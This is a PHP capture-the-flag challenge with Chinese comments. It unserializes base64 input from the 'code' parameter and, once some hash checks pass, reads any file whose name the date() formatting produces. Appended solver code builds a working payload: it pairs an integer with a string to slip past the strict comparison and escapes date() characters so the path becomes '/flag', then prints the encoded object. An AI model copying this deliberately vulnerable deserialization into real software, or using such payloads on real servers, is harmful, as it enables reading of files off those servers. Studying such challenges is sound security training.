<?php
error_reporting(0);
highlight_file(__FILE__);
class date{
    public $a;
    public $b;
    public $file;
    // 当对象被反序列化时 调用 __wakep
    public function __wakeup()
    {
        // 如果 $a 或者 $b 是数组, 终止程序
        // 也就是说我们不能使用 a=[1]&b=[2]
        if(is_array($this->a)||is_array($this->b)){
            die('no array');
        }
        // 强比较, 要求 a!==b 并且 md5(a)===md5(b) 并且 sha1(a)===sha1(b)
        if( ($this->a !== $this->b) && (md5($this->a) === md5($this->b)) && (sha1($this->a)=== sha1($this->b)) ){
            // 格式化字符
            $content=date($this->file);
            // 生成id并拼接.txt 得到 类似 sa15ds1a5.txt
            $uuid=uniqid().'.txt';
            // 将 $content 的内容写入到 $uuid 的文件中
            file_put_contents($uuid,$content);
            // file_get_contents($uuid)：读取刚才写入的文件内容
            // 然后将 '/((\s)*(\n)+(\s)*)/i' 匹配任意空白字符后跟至少一个换行符 再跟任意空白字符的组合
            $data=preg_replace('/((\s)*(\n)+(\s)*)/i','',file_get_contents($uuid));
            // 将上一步 preg_replace 返回的字符串 $data 当作 文件名 再次使用 file_get_contents 读取 
            echo file_get_contents($data);
        }
        else{
            die();
        }
    }
}
// 先base64解码后反序列化
// unserialize(base64_decode($_GET['code']));

$a = new date();
$a -> a = 1;
$a -> b = '1';
$a -> file = '/f\l\a\g';
echo(base64_encode(serialize($a)));
?>